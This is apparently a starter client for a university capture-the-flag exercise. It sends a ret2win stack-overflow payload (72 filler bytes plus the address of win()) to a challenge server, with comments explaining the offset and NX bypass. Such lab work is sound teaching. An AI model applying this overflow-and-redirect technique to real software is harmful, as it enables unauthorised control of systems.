"""Windows-friendly starter client. Run with: py client.py"""
import json
import struct
from urllib.request import Request, urlopen

BASE_URL = "https://pebble.dcs.gla.ac.uk:5012"


def get_info():
    with urlopen(BASE_URL + "/info") as response:
        return json.load(response)


def run(payload):
    request = Request(BASE_URL + "/run",
                      data=json.dumps({"payload_hex": payload.hex()}).encode(),
                      headers={"Content-Type": "application/json"}, method="POST")
    with urlopen(request) as response:
        return json.load(response)


def p64(value):
    """Encode a 64-bit value in the little-endian order used by x86-64."""
    return struct.pack("<Q", value)


if __name__ == "__main__":
    print("Service information:")
    print(json.dumps(get_info(), indent=2))

    # challenge.c's vulnerable() reserves 72 bytes on the stack, then "ret" (ret=return) pops whatever comes right after as the return address.
    # void win(void) { show_flag(); } --> win() is the function to return the flag

    # NX blocks injected shellcode, but win() already exists in the binary, so we
    # just need the saved return address to point at win() (ret2win):

    # 72 bytes of buffer and overwrite the saved return address to point to win()
    # 0x401281 is win()'s address

    # sub $0x48, %rsp --> 0x48 is hex -> 0x48 = (4×16) + 8 = 64 + 8 = 72
    payload = b"A" * 72 + p64(0x401281)    # fills the buffer
    print(run(payload))
